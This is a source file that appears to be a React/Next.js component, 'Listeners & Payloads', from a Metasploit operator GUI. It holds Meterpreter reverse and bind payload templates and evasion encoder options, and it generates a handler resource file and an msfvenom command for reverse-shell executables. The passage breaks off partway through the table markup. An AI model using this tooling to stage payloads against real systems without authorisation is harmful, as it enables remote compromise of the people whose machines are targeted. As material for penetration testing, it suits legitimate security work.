'use client';

import React, { useMemo, useState } from 'react';
import Link from 'next/link';
import {
  AlertTriangle,
  ArrowUpRight,
  Check,
  Copy,
  Download,
  Hammer,
  Layers,
  Monitor,
  Play,
  Plus,
  Radio,
  RefreshCw,
  RotateCw,
  Settings,
  ShieldCheck,
  Square,
  X,
} from 'lucide-react';
import { useNexus } from '@/lib/nexus-store';
import { ListenerHandler } from '@/lib/nexus-data';
import {
  cx,
  PageHeader,
  Panel,
  StatCard,
  StatusPill,
  Switch,
  ToolButton,
} from './ui/primitives';

type PayloadPlatform = 'Windows' | 'Linux' | 'PHP' | 'Multi';
type PayloadArch = 'x64' | 'x86' | 'php' | 'cmd';
type PayloadType =
  | 'Reverse TCP (Staged)'
  | 'Reverse HTTPS (Staged)'
  | 'Reverse HTTP (Staged)'
  | 'Reverse TCP (Stageless)'
  | 'Bind TCP';
type PayloadFormat = 'exe' | 'elf' | 'raw' | 'ps1' | 'php';

interface PayloadTemplate {
  payload: string;
  platform: PayloadPlatform;
  arch: PayloadArch;
  type: PayloadType;
  protocol: ListenerHandler['protocol'];
  defaultPort: number;
  defaultFormat: PayloadFormat;
}

interface GeneratedArtifact {
  id: string;
  filename: string;
  format: PayloadFormat;
  sizeBytes: number;
  sha256: string;
  payload: string;
  content: string;
  createdAt: string;
}

const PAYLOAD_TEMPLATES: PayloadTemplate[] = [
  {
    payload: 'windows/x64/meterpreter/reverse_tcp',
    platform: 'Windows',
    arch: 'x64',
    type: 'Reverse TCP (Staged)',
    protocol: 'TCP',
    defaultPort: 4444,
    defaultFormat: 'exe',
  },
  {
    payload: 'windows/x64/meterpreter/reverse_https',
    platform: 'Windows',
    arch: 'x64',
    type: 'Reverse HTTPS (Staged)',
    protocol: 'HTTPS',
    defaultPort: 443,
    defaultFormat: 'exe',
  },
  {
    payload: 'windows/x64/meterpreter_reverse_tcp',
    platform: 'Windows',
    arch: 'x64',
    type: 'Reverse TCP (Stageless)',
    protocol: 'TCP',
    defaultPort: 4444,
    defaultFormat: 'exe',
  },
  {
    payload: 'windows/x64/shell/reverse_tcp',
    platform: 'Windows',
    arch: 'x64',
    type: 'Reverse TCP (Staged)',
    protocol: 'TCP',
    defaultPort: 5555,
    defaultFormat: 'exe',
  },
  {
    payload: 'windows/meterpreter/reverse_tcp',
    platform: 'Windows',
    arch: 'x86',
    type: 'Reverse TCP (Staged)',
    protocol: 'TCP',
    defaultPort: 4444,
    defaultFormat: 'exe',
  },
  {
    payload: 'linux/x64/meterpreter/reverse_tcp',
    platform: 'Linux',
    arch: 'x64',
    type: 'Reverse TCP (Staged)',
    protocol: 'TCP',
    defaultPort: 4445,
    defaultFormat: 'elf',
  },
  {
    payload: 'linux/x64/meterpreter/reverse_http',
    platform: 'Linux',
    arch: 'x64',
    type: 'Reverse HTTP (Staged)',
    protocol: 'HTTP',
    defaultPort: 8080,
    defaultFormat: 'elf',
  },
  {
    payload: 'linux/x86/meterpreter/reverse_tcp',
    platform: 'Linux',
    arch: 'x86',
    type: 'Reverse TCP (Staged)',
    protocol: 'TCP',
    defaultPort: 4445,
    defaultFormat: 'elf',
  },
  {
    payload: 'php/meterpreter/reverse_tcp',
    platform: 'PHP',
    arch: 'php',
    type: 'Reverse TCP (Staged)',
    protocol: 'TCP',
    defaultPort: 8443,
    defaultFormat: 'php',
  },
  {
    payload: 'generic/shell_reverse_tcp',
    platform: 'Multi',
    arch: 'cmd',
    type: 'Reverse TCP (Stageless)',
    protocol: 'TCP',
    defaultPort: 4444,
    defaultFormat: 'raw',
  },
  {
    payload: 'windows/x64/meterpreter/bind_tcp',
    platform: 'Windows',
    arch: 'x64',
    type: 'Bind TCP',
    protocol: 'TCP',
    defaultPort: 4444,
    defaultFormat: 'exe',
  },
];

const FORMAT_META: Record<PayloadFormat, { label: string; ext: string; short: string }> = {
  exe: { label: 'Executable (.exe)', ext: 'exe', short: 'EXE' },
  elf: { label: 'ELF (.elf)', ext: 'elf', short: 'ELF' },
  raw: { label: 'Raw (.bin)', ext: 'bin', short: 'Raw' },
  ps1: { label: 'PowerShell (.ps1)', ext: 'ps1', short: 'PS1' },
  php: { label: 'PHP (.php)', ext: 'php', short: 'PHP' },
};

const ENCODER_OPTIONS = [
  { value: 'none', label: 'None' },
  { value: 'x64/xor_dynamic', label: 'x64/xor_dynamic' },
  { value: 'x86/shikata_ga_nai', label: 'x86/shikata_ga_nai' },
  { value: 'cmd/powershell_base64', label: 'cmd/powershell_base64' },
];

const EXITFUNC_OPTIONS = ['thread', 'process', 'seh', 'none'] as const;

function emitListenerConsole(line: string) {
  window.dispatchEvent(new CustomEvent('nexus-task-stream', { detail: { line } }));
}

function protocolFromPayload(payload: string): ListenerHandler['protocol'] {
  const lower = payload.toLowerCase();
  if (lower.includes('https')) return 'HTTPS';
  if (lower.includes('http')) return 'HTTP';
  if (lower.includes('dns')) return 'DNS';
  return 'TCP';
}

function formatMiddleSlug(type: PayloadType): string {
  if (type === 'Bind TCP') return 'bind';
  if (type.includes('HTTPS')) return 'https';
  if (type.includes('HTTP')) return 'http';
  return 'rev';
}

async function computeSha256Hex(text: string): Promise<string> {
  const data = new TextEncoder().encode(text);
  const digest = await window.crypto.subtle.digest('SHA-256', data);
  return Array.from(new Uint8Array(digest))
    .map((b) => b.toString(16).padStart(2, '0'))
    .join('');
}

export function ListenersView() {
  const {
    workspace,
    listeners,
    addListener,
    toggleListenerStatus,
    sessions,
    safeMode,
    setSafeMode,
    taskSettings,
    refreshFrameworkInventory,
  } = useNexus();

  const [selectedId, setSelectedId] = useState<string>(listeners[0]?.id ?? '');
  const [showCreateForm, setShowCreateForm] = useState(false);
  const [showSettingsPanel, setShowSettingsPanel] = useState(false);
  const [refreshing, setRefreshing] = useState(false);
  const [submittingHandler, setSubmittingHandler] = useState(false);

  // Inline create listener modal/bar state
  const [createName, setCreateName] = useState('');
  const [createPayload, setCreatePayload] = useState(PAYLOAD_TEMPLATES[0].payload);
  const [createLhost, setCreateLhost] = useState('');
  const [createLport, setCreateLport] = useState('4444');
  const [createProtocol, setCreateProtocol] = useState<ListenerHandler['protocol']>('TCP');
  const [createExitOnSession, setCreateExitOnSession] = useState(false);

  // Track ExitOnSession flag per listener id locally for display
  const [exitOnSessionMap, setExitOnSessionMap] = useState<Record<string, boolean>>({});

  // Payload Builder & Option Inspector state
  const [platform, setPlatform] = useState<PayloadPlatform>('Windows');
  const [arch, setArch] = useState<PayloadArch>('x64');
  const [payloadType, setPayloadType] = useState<PayloadType>('Reverse TCP (Staged)');
  const [selectedPayload, setSelectedPayload] = useState(PAYLOAD_TEMPLATES[0].payload);
  const [builderLhost, setBuilderLhost] = useState('');
  const [builderLport, setBuilderLport] = useState('4444');
  const [exitFunc, setExitFunc] = useState<(typeof EXITFUNC_OPTIONS)[number]>('thread');
  const [encoder, setEncoder] = useState('x64/xor_dynamic');
  const [iterations, setIterations] = useState('3');
  const [format, setFormat] = useState<PayloadFormat>('exe');
  const [generatedArtifacts, setGeneratedArtifacts] = useState<GeneratedArtifact[]>([]);
  const [activeArtifact, setActiveArtifact] = useState<GeneratedArtifact | null>(null);
  const [copiedHash, setCopiedHash] = useState(false);
  const [builderMessage, setBuilderMessage] = useState<string | null>(null);

  const selectedListener =
    listeners.find((l) => l.id === selectedId) ?? listeners[0] ?? null;

  const activeListeners = useMemo(
    () => listeners.filter((l) => l.status === 'Listening').length,
    [listeners],
  );

  const boundInterfaces = useMemo(() => {
    const seen = new Set<string>();
    for (const lst of listeners) {
      const host = lst.lhost.trim();
      if (host) seen.add(host);
    }
    return Array.from(seen);
  }, [listeners]);

  const protocolBreakdown = useMemo(() => {
    if (listeners.length === 0) return 'No active multi/handler jobs';
    const counts = new Map<string, number>();
    for (const lst of listeners) {
      const label = lst.protocol === 'TCP' ? 'Reverse TCP' : lst.protocol;
      counts.set(label, (counts.get(label) ?? 0) + 1);
    }
    return Array.from(counts.entries())
      .map(([label, count]) => `${count} ${label}`)
      .join(', ');
  }, [listeners]);

  const artifactBreakdown = useMemo(() => {
    if (generatedArtifacts.length === 0) return 'No deployment artifacts staged';
    const counts = new Map<string, number>();
    for (const art of generatedArtifacts) {
      const label = FORMAT_META[art.format].short;
      counts.set(label, (counts.get(label) ?? 0) + 1);
    }
    return Array.from(counts.entries())
      .map(([label, count]) => `${count} ${label}`)
      .join(', ');
  }, [generatedArtifacts]);

  const matchingPayloads = useMemo(() => {
    const exact = PAYLOAD_TEMPLATES.filter(
      (tpl) => tpl.platform === platform && tpl.arch === arch && tpl.type === payloadType,
    );
    if (exact.length > 0) return exact;
    const byPlatform = PAYLOAD_TEMPLATES.filter((tpl) => tpl.platform === platform);
    return byPlatform.length > 0 ? byPlatform : PAYLOAD_TEMPLATES;
  }, [platform, arch, payloadType]);

  const previewFilename = useMemo(() => {
    const portNum = Math.max(1, Math.min(65535, Number(builderLport) || 4444));
    return `payload_${arch}_${formatMiddleSlug(payloadType)}_${portNum}.${FORMAT_META[format].ext}`;
  }, [arch, payloadType, builderLport, format]);

  const activeSessionCount = useMemo(
    () => sessions.filter((s) => s.status !== 'Closed').length,
    [sessions],
  );

  const csrfToken = async (): Promise<string> => {
    let token = sessionStorage.getItem('nexus_csrf_token');
    if (!token) {
      const response = await fetch('/api/auth/session', { cache: 'no-store' });
      if (!response.ok) throw new Error('Could not validate the operator session.');
      const payload = (await response.json()) as { csrf_token?: string };
      token = payload.csrf_token ?? null;
    }
    if (!token) throw new Error('The session CSRF token is unavailable.');
    return token;
  };

  const handleSelectListener = (listener: ListenerHandler) => {
    setSelectedId(listener.id);
    setSelectedPayload(listener.payload);
    setBuilderLhost(listener.lhost);
    setBuilderLport(String(listener.lport));
    const matched = PAYLOAD_TEMPLATES.find((tpl) => tpl.payload === listener.payload);
    if (matched) {
      setPlatform(matched.platform);
      setArch(matched.arch);
      setPayloadType(matched.type);
      setFormat(matched.defaultFormat);
    }
  };

  const handlePlatformChange = (nextPlatform: PayloadPlatform) => {
    setPlatform(nextPlatform);
    const nextArch: PayloadArch =
      nextPlatform === 'PHP' ? 'php' : nextPlatform === 'Multi' ? 'cmd' : 'x64';
    setArch(nextArch);
    const candidate =
      PAYLOAD_TEMPLATES.find((t) => t.platform === nextPlatform && t.arch === nextArch) ??
      PAYLOAD_TEMPLATES.find((t) => t.platform === nextPlatform);
    if (candidate) {
      setPayloadType(candidate.type);
      setSelectedPayload(candidate.payload);
      setBuilderLport(String(candidate.defaultPort));
      setFormat(candidate.defaultFormat);
    }
  };

  const handleArchChange = (nextArch: PayloadArch) => {
    setArch(nextArch);
    const candidate =
      PAYLOAD_TEMPLATES.find((t) => t.platform === platform && t.arch === nextArch) ??
      PAYLOAD_TEMPLATES.find((t) => t.arch === nextArch);
    if (candidate) {
      setPlatform(candidate.platform);
      setPayloadType(candidate.type);
      setSelectedPayload(candidate.payload);
      setFormat(candidate.defaultFormat);
    }
  };

  const handleTypeChange = (nextType: PayloadType) => {
    setPayloadType(nextType);
    const candidate =
      PAYLOAD_TEMPLATES.find(
        (t) => t.platform === platform && t.arch === arch && t.type === nextType,
      ) ?? PAYLOAD_TEMPLATES.find((t) => t.type === nextType);
    if (candidate) {
      setSelectedPayload(candidate.payload);
      setBuilderLport(String(candidate.defaultPort));
      setFormat(candidate.defaultFormat);
    }
  };

  const handleRefreshHandlers = async () => {
    setRefreshing(true);
    try {
      await refreshFrameworkInventory();
      emitListenerConsole('[*] Refreshed Framework handler and job inventory.');
    } catch (error) {
      emitListenerConsole(
        '[!] ' + (error instanceof Error ? error.message : 'Unable to refresh Framework handlers.'),
      );
    } finally {
      setRefreshing(false);
    }
  };

  const handleToggleListener = async (
    listener: ListenerHandler,
    forcedAction?: 'start' | 'stop',
  ) => {
    if (!workspace) {
      emitListenerConsole('[!] Select a persisted workspace first.');
      return;
    }
    const action = forcedAction ?? (listener.status === 'Listening' ? 'stop' : 'start');
    try {
      const response = await fetch(
        `/api/listeners/${encodeURIComponent(workspace)}/${encodeURIComponent(listener.id)}/${action}`,
        {
          method: 'POST',
          headers: { 'X-CSRF-Token': await csrfToken() },
          cache: 'no-store',
        },
      );
      const payload = (await response.json().catch(() => ({}))) as { error?: string };
      if (!response.ok) {
        throw new Error(payload.error ?? `Framework rejected the listener ${action} request.`);
      }
      if (
        (action === 'stop' && listener.status === 'Listening') ||
        (action === 'start' && listener.status !== 'Listening')
      ) {
        toggleListenerStatus(listener.id);
      }
      emitListenerConsole(
        `[+] Framework listener ${action} request accepted for ${listener.lhost}:${listener.lport}.`,
      );
    } catch (error) {
      emitListenerConsole(
        '[!] ' + (error instanceof Error ? error.message : 'Listener action failed.'),
      );
    }
  };

  const handleRestartListener = async (listener: ListenerHandler) => {
    if (!workspace) {
      emitListenerConsole('[!] Select a persisted workspace first.');
      return;
    }
    if (listener.status === 'Listening') {
      await handleToggleListener(listener, 'stop');
    }
    await handleToggleListener(listener, 'start');
  };

  const saveListenerToWorkspace = async ({
    name,
    payload,
    lhost,
    lport,
    protocol,
    exitOnSession,
    startImmediately,
  }: {
    name: string;
    payload: string;
    lhost: string;
    lport: number;
    protocol: ListenerHandler['protocol'];
    exitOnSession: boolean;
    startImmediately: boolean;
  }) => {
    if (!lhost.trim()) {
      const msg = 'Enter an LHOST bind address before configuring a listener.';
      setBuilderMessage(msg);
      emitListenerConsole('[!] ' + msg);
      return;
    }
    if (!workspace) {
      const msg = 'Select a persisted workspace before configuring a listener.';
      setBuilderMessage(msg);
      emitListenerConsole('[!] ' + msg);
      return;
    }

    setSubmittingHandler(true);
    setBuilderMessage(null);
    try {
      const token = await csrfToken();
      const response = await fetch(`/api/listeners/${encodeURIComponent(workspace)}`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'X-CSRF-Token': token },
        cache: 'no-store',
        body: JSON.stringify({
          name,
          payload,
          lhost: lhost.trim(),
          lport,
          protocol,
        }),
      });
      const result = (await response.json().catch(() => ({}))) as { id?: string; error?: string };
      if (!response.ok || !result.id) {
        throw new Error(result.error ?? 'Listener configuration could not be saved.');
      }

      let status: ListenerHandler['status'] = 'Paused';
      if (startImmediately) {
        const startRes = await fetch(
          `/api/listeners/${encodeURIComponent(workspace)}/${encodeURIComponent(result.id)}/start`,
          {
            method: 'POST',
            headers: { 'X-CSRF-Token': token },
            cache: 'no-store',
          },
        );
        if (startRes.ok) {
          status = 'Listening';
          emitListenerConsole(
            `[+] Started multi/handler ${name} (${payload}) on ${lhost.trim()}:${lport}.`,
          );
        } else {
          const startErr = (await startRes.json().catch(() => ({}))) as { error?: string };
          emitListenerConsole(
            `[!] Listener saved (${result.id}), but start failed: ${startErr.error ?? 'Framework unavailable.'}`,
          );
        }
      } else {
        emitListenerConsole(
          `[+] Saved listener configuration for ${lhost.trim()}:${lport}. Handler is paused.`,
        );
      }

      addListener({
        id: result.id,
        name,
        payload,
        lhost: lhost.trim(),
        lport,
        protocol,
        status,
      });
      setExitOnSessionMap((prev) => ({ ...prev, [result.id!]: exitOnSession }));
      setSelectedId(result.id);
      setShowCreateForm(false);
    } catch (error) {
      const msg = error instanceof Error ? error.message : 'Listener configuration failed.';
      setBuilderMessage(msg);
      emitListenerConsole('[!] ' + msg);
    } finally {
      setSubmittingHandler(false);
    }
  };

  const handleCreateFormSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    const parsedPort = Math.max(1, Math.min(65535, Number(createLport) || 4444));
    const trimmedName = createName.trim() || `${createProtocol.toLowerCase()}_handler_${parsedPort}`;
    void saveListenerToWorkspace({
      name: trimmedName,
      payload: createPayload,
      lhost: createLhost,
      lport: parsedPort,
      protocol: createProtocol,
      exitOnSession: createExitOnSession,
      startImmediately: false,
    });
  };

  const handleStartFromBuilder = () => {
    const parsedPort = Math.max(1, Math.min(65535, Number(builderLport) || 4444));
    const protocol = protocolFromPayload(selectedPayload);
    const handlerName = `${platform.toLowerCase()}_${formatMiddleSlug(payloadType)}_${parsedPort}`;
    void saveListenerToWorkspace({
      name: handlerName,
      payload: selectedPayload,
      lhost: builderLhost,
      lport: parsedPort,
      protocol,
      exitOnSession: false,
      startImmediately: true,
    });
  };

  const handleGenerateArtifact = async () => {
    const parsedPort = Math.max(1, Math.min(65535, Number(builderLport) || 4444));
    const hostVal = builderLhost.trim();
    if (!hostVal) {
      const msg = 'Enter an LHOST address in the Payload Builder before generating an artifact.';
      setBuilderMessage(msg);
      emitListenerConsole('[!] ' + msg);
      return;
    }

    setBuilderMessage(null);
    const parsedIterations = encoder === 'none' ? 0 : Math.max(1, Math.min(20, Number(iterations) || 1));
    const encoderFlags = encoder !== 'none' ? ` -e ${encoder} -i ${parsedIterations}` : '';
    const resourceLines = [
      `# Metasploit Nexus Handler & Payload Specification`,
      `# Generated: ${new Date().toISOString()}`,
      `# Safe Mode: ${safeMode ? 'enforced' : 'standard'}`,
      `use exploit/multi/handler`,
      `set PAYLOAD ${selectedPayload}`,
      `set LHOST ${hostVal}`,
      `set LPORT ${parsedPort}`,
      `set EXITFUNC ${exitFunc}`,
      `run -j`,
      ``,
      `# Equivalent msfvenom build command:`,
      `# msfvenom -p ${selectedPayload} LHOST=${hostVal} LPORT=${parsedPort} EXITFUNC=${exitFunc}${encoderFlags} -f ${format} -o ${previewFilename}`,
      ``,
    ];
    const content = resourceLines.join('\n');
    const sha256 = await computeSha256Hex(content);
    const sizeBytes = new TextEncoder().encode(content).length;
    const rcFilename = `${previewFilename}.rc`;

    const artifact: GeneratedArtifact = {
      id: `art-${Date.now()}`,
      filename: rcFilename,
      format,
      sizeBytes,
      sha256,
      payload: selectedPayload,
      content,
      createdAt: new Date().toTimeString().slice(0, 8),
    };

    setGeneratedArtifacts((prev) => [artifact, ...prev]);
    setActiveArtifact(artifact);
    emitListenerConsole(
      `[+] Staged handler specification ${rcFilename} (${sizeBytes} B, SHA-256 ${sha256.slice(0, 12)}…). Binary compilation requires msfvenom on the Framework host.`,
    );
  };

  const handleDownloadArtifact = (artifact: GeneratedArtifact) => {
    const blob = new Blob([artifact.content], { type: 'text/plain;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const link = document.createElement('a');
    link.href = url;
    link.download = artifact.filename;
    link.click();
    URL.revokeObjectURL(url);
  };

  const handleCopySha256 = async () => {
    if (!activeArtifact) return;
    try {
      await navigator.clipboard.writeText(activeArtifact.sha256);
      setCopiedHash(true);
      window.setTimeout(() => setCopiedHash(false), 1500);
    } catch {
      emitListenerConsole('[!] Clipboard access was denied by the browser.');
    }
  };

  return (
    <main className="flex-1 px-gutter-lg pt-gutter-md pb-gutter-md flex flex-col gap-gutter-md bg-dark-background min-w-0">
      <PageHeader
        title="Listeners & Payloads"
        subtitle="Manage multi/handler background listeners, stage payloads, and build deployment artifacts"
        actions={
          <>
            <ToolButton
              variant="primary"
              icon={
                showCreateForm ? (
                  <X className="w-3.5 h-3.5" aria-hidden="true" />
                ) : (
                  <Plus className="w-3.5 h-3.5" aria-hidden="true" />
                )
              }
              onClick={() => setShowCreateForm((v) => !v)}
            >
              {showCreateForm ? 'Cancel' : 'Start New Listener'}
            </ToolButton>
            <ToolButton
              icon={<Settings className="w-3.5 h-3.5" aria-hidden="true" />}
              onClick={() => setShowSettingsPanel((v) => !v)}
            >
              Global Handler Settings
            </ToolButton>
            <ToolButton
              icon={
                <RefreshCw
                  className={cx('w-3.5 h-3.5', refreshing && 'animate-spin')}
                  aria-hidden="true"
                />
              }
              onClick={() => void handleRefreshHandlers()}
              disabled={refreshing}
            >
              Refresh Handlers
            </ToolButton>
          </>
        }
      />

      {/* Global Handler Settings Drawer (inline when toggled) */}
      {showSettingsPanel && (
        <Panel
          title="Global Handler Settings"
          icon={<Settings className="w-4 h-4 text-dark-primary" aria-hidden="true" />}
          headerRight={
            <div className="flex items-center gap-3">
              <Link
                href="/tasks/settings"
                className="font-label text-label-sm text-dark-primary hover:underline"
              >
                Open Task Engine Settings
              </Link>
              <button
                type="button"
                onClick={() => setShowSettingsPanel(false)}
                aria-label="Close global handler settings"
                className="text-dark-on-surface-variant hover:text-dark-on-surface cursor-pointer"
              >
                <X className="w-4 h-4" aria-hidden="true" />
              </button>
            </div>
          }
        >
          <div className="grid grid-cols-1 md:grid-cols-3 gap-gutter-md items-center font-body text-body-sm">
            <div className="flex items-center justify-between gap-3 rounded bg-dark-surface-container border border-dark-outline-variant px-gutter-md py-gutter-sm">
              <div>
                <div className="font-label text-label-md text-dark-on-surface">
                  Enforce Safe Mode Guardrails
                </div>
                <div className="text-body-sm text-dark-on-surface-variant">
                  Rate-limit &amp; payload integrity verification
                </div>
              </div>
              <Switch
                checked={safeMode}
                onChange={(next) => setSafeMode(next)}
                label="Toggle Safe Mode guardrails"
              />
            </div>
            <div className="rounded bg-dark-surface-container border border-dark-outline-variant px-gutter-md py-gutter-sm">
              <div className="font-label text-label-sm text-dark-on-surface-variant">
                Concurrent Job Cap / Timeout
              </div>
              <div className="font-mono text-mono-sm text-dark-on-surface tabular-nums mt-0.5">
                Max {taskSettings.maxConcurrentJobs} jobs · {taskSettings.jobTimeoutMin}m timeout
              </div>
            </div>
            <div className="rounded bg-dark-surface-container border border-dark-outline-variant px-gutter-md py-gutter-sm">
              <div className="font-label text-label-sm text-dark-on-surface-variant">
                Active Framework Sessions
              </div>
              <div className="font-mono text-mono-sm text-dark-on-surface tabular-nums mt-0.5">
                {activeSessionCount} active ·{' '}
                <Link href="/sessions" className="text-dark-primary hover:underline">
                  Open Session Manager
                </Link>
              </div>
            </div>
          </div>
        </Panel>
      )}

      {/* Inline Start New Listener Form */}
      {showCreateForm && (
        <Panel
          title="Configure New Listener"
          icon={<Radio className="w-4 h-4 text-dark-primary" aria-hidden="true" />}
          className="border-dark-primary/50"
        >
          <form
            onSubmit={handleCreateFormSubmit}
            className="grid grid-cols-1 sm:grid-cols-12 gap-gutter-sm items-end"
          >
            <label className="sm:col-span-3 flex flex-col gap-1">
              <span className="font-label text-label-sm text-dark-on-surface-variant">
                Handler Name
              </span>
              <input
                type="text"
                placeholder="e.g. windows_reverse_meterpreter"
                value={createName}
                onChange={(e) => setCreateName(e.target.value)}
                className="rounded bg-dark-surface-container border border-dark-outline-variant px-2.5 py-1.5 font-body text-body-sm text-dark-on-surface placeholder:text-dark-on-surface-variant focus:border-dark-primary outline-none"
              />
            </label>
            <label className="sm:col-span-4 flex flex-col gap-1">
              <span className="font-label text-label-sm text-dark-on-surface-variant">
                Payload Module
              </span>
              <select
                value={createPayload}
                onChange={(e) => {
                  const chosen = PAYLOAD_TEMPLATES.find((p) => p.payload === e.target.value);
                  setCreatePayload(e.target.value);
                  if (chosen) {
                    setCreateProtocol(chosen.protocol);
                    setCreateLport(String(chosen.defaultPort));
                  }
                }}
                className="rounded bg-dark-surface-container border border-dark-outline-variant px-2.5 py-1.5 font-mono text-mono-sm text-dark-on-surface focus:border-dark-primary outline-none"
              >
                {PAYLOAD_TEMPLATES.map((preset) => (
                  <option key={preset.payload} value={preset.payload}>
                    {preset.payload}
                  </option>
                ))}
              </select>
            </label>
            <label className="sm:col-span-2 flex flex-col gap-1">
              <span className="font-label text-label-sm text-dark-on-surface-variant">LHOST</span>
              <input
                type="text"
                placeholder="e.g. 10.0.4.5"
                value={createLhost}
                onChange={(e) => setCreateLhost(e.target.value)}
                className="rounded bg-dark-surface-container border border-dark-outline-variant px-2.5 py-1.5 font-mono text-mono-sm text-dark-on-surface placeholder:text-dark-on-surface-variant focus:border-dark-primary outline-none"
              />
            </label>
            <label className="sm:col-span-1 flex flex-col gap-1">
              <span className="font-label text-label-sm text-dark-on-surface-variant">LPORT</span>
              <input
                type="number"
                min={1}
                max={65535}
                value={createLport}
                onChange={(e) => setCreateLport(e.target.value)}
                className="rounded bg-dark-surface-container border border-dark-outline-variant px-2.5 py-1.5 font-mono text-mono-sm text-dark-on-surface focus:border-dark-primary outline-none tabular-nums"
              />
            </label>
            <label className="sm:col-span-2 flex items-center gap-2 pb-1.5 cursor-pointer">
              <input
                type="checkbox"
                checked={createExitOnSession}
                onChange={(e) => setCreateExitOnSession(e.target.checked)}
                className="rounded border-dark-outline-variant accent-dark-primary-container"
              />
              <span className="font-label text-label-sm text-dark-on-surface-variant">
                ExitOnSession
              </span>
            </label>
            <div className="sm:col-span-12 flex justify-end gap-gutter-sm pt-1">
              <ToolButton onClick={() => setShowCreateForm(false)}>Cancel</ToolButton>
              <ToolButton
                type="submit"
                variant="primary"
                disabled={submittingHandler}
              >
                {submittingHandler ? 'Saving…' : 'Save Configuration'}
              </ToolButton>
            </div>
          </form>
        </Panel>
      )}

      {/* 4-Column KPI Row */}
      <section className="grid grid-cols-1 sm:grid-cols-2 xl:grid-cols-4 gap-gutter-md">
        <StatCard
          title="Active Handlers"
          icon={<Radio className="w-4 h-4 text-success shrink-0" aria-hidden="true" />}
          value={`${activeListeners} Running`}
          caption={protocolBreakdown}
        />
        <StatCard
          title="Bound Interfaces"
          icon={<Layers className="w-4 h-4 text-dark-primary shrink-0" aria-hidden="true" />}
          value={
            boundInterfaces.length > 0 ? (
              <span className="truncate block text-[20px] leading-8">{boundInterfaces[0]}</span>
            ) : (
              'None bound'
            )
          }
          caption={
            boundInterfaces.length > 1
              ? boundInterfaces.slice(1).join(', ')
              : boundInterfaces.length === 1
                ? `${listeners.length} configured binding`
                : 'No bound interfaces reported'
          }
        />
        <StatCard
          title="Staged Artifacts"
          icon={<Hammer className="w-4 h-4 text-dark-primary shrink-0" aria-hidden="true" />}
          value={`${generatedArtifacts.length} Generated`}
          caption={artifactBreakdown}
        />
        <StatCard
          title={safeMode ? 'Safe Mode Active' : 'Safe Mode Inactive'}
          icon={
            <ShieldCheck
              className={cx(
                'w-4 h-4 shrink-0',
                safeMode ? 'text-warning' : 'text-dark-primary',
              )}
              aria-hidden="true"
            />
          }
          value={safeMode ? 'Guardrail Active' : 'Standard Mode'}
          caption={
            safeMode
              ? 'Rate-limit & verification enforced'
              : 'Standard handler & payload checks'
          }
        />
      </section>

      {/* Main Split Workspace: Left Matrix (8 cols) + Right Payload Builder (4 cols) */}
      <div className="grid grid-cols-12 gap-gutter-md flex-1 min-h-0">
        {/* Left: Active Listeners & Handlers Transposed Matrix */}
        <div className="col-span-12 xl:col-span-8 flex flex-col gap-gutter-md min-w-0">
          <Panel
            title="Active Listeners & Handlers"
            headerRight={
              <span className="font-mono text-mono-sm text-dark-on-surface-variant tabular-nums">
                {listeners.length} configured
              </span>
            }
            className="flex-1"
            bodyClassName="p-0 flex-1 flex flex-col"
          >
            <div className="overflow-x-auto flex-1">
              <table className="w-full text-left border-collapse">
                <thead>
                  <tr className="border-y border-dark-outline-variant bg-dark-surface-container-high font-label text-label-sm text-dark-on-surface">
                    <th className="py-2.5 px-3 w-36 font-semibold text-dark-on-surface-variant">
                      Job ID
                    </th>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => {
                        const isSelected = selectedListener?.id === lst.id;
                        return (
                          <th
                            key={lst.id}
                            onClick={() => handleSelectListener(lst)}
                            className={cx(
                              'py-2.5 px-3 font-mono text-mono-sm font-semibold cursor-pointer transition-colors min-w-[210px]',
                              isSelected
                                ? 'bg-dark-secondary-container/40 text-dark-primary'
                                : 'text-dark-on-surface hover:bg-dark-surface-container',
                            )}
                          >
                            #{lst.id}
                          </th>
                        );
                      })
                    ) : (
                      <th className="py-2.5 px-3 font-mono text-mono-sm font-normal text-dark-on-surface-variant">
                        —
                      </th>
                    )}
                  </tr>
                </thead>
                <tbody className="divide-y divide-dark-outline-variant/60 font-body text-body-sm">
                  {/* Handler Name */}
                  <tr>
                    <td className="py-2.5 px-3 text-dark-on-surface-variant font-label text-label-sm whitespace-nowrap">
                      Handler Name
                    </td>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => (
                        <td
                          key={lst.id}
                          onClick={() => handleSelectListener(lst)}
                          className={cx(
                            'py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface cursor-pointer',
                            selectedListener?.id === lst.id && 'bg-dark-secondary-container/20',
                          )}
                        >
                          {lst.name}
                        </td>
                      ))
                    ) : (
                      <td className="py-2.5 px-3 text-dark-on-surface-variant">
                        No active handlers configured in workspace
                      </td>
                    )}
                  </tr>

                  {/* Payload Module */}
                  <tr>
                    <td className="py-2.5 px-3 text-dark-on-surface-variant font-label text-label-sm whitespace-nowrap">
                      Payload Module
                    </td>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => (
                        <td
                          key={lst.id}
                          onClick={() => handleSelectListener(lst)}
                          className={cx(
                            'py-2.5 px-3 font-mono text-mono-sm text-dark-primary cursor-pointer',
                            selectedListener?.id === lst.id && 'bg-dark-secondary-container/20',
                          )}
                        >
                          {lst.payload}
                        </td>
                      ))
                    ) : (
                      <td className="py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface-variant">
                        —
                      </td>
                    )}
                  </tr>

                  {/* LHOST */}
                  <tr>
                    <td className="py-2.5 px-3 text-dark-on-surface-variant font-label text-label-sm whitespace-nowrap">
                      LHOST
                    </td>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => (
                        <td
                          key={lst.id}
                          onClick={() => handleSelectListener(lst)}
                          className={cx(
                            'py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface tabular-nums cursor-pointer',
                            selectedListener?.id === lst.id && 'bg-dark-secondary-container/20',
                          )}
                        >
                          {lst.lhost}
                        </td>
                      ))
                    ) : (
                      <td className="py-2.5 px-3 font-mono text-mono-sm text-dark-on-surface-variant">
                        —
                      </td>
                    )}
                  </tr>

                  {/* LPORT */}
                  <tr>
                    <td className="py-2.5 px-3 text-dark-on-surface-variant font-label text-label-sm whitespace-nowrap">
                      LPORT
                    </td>
                    {listeners.length > 0 ? (
                      listeners.map((lst) => (
                        <td
                          key={lst.id}
                          onClick={() => handleSelectListener(lst)}
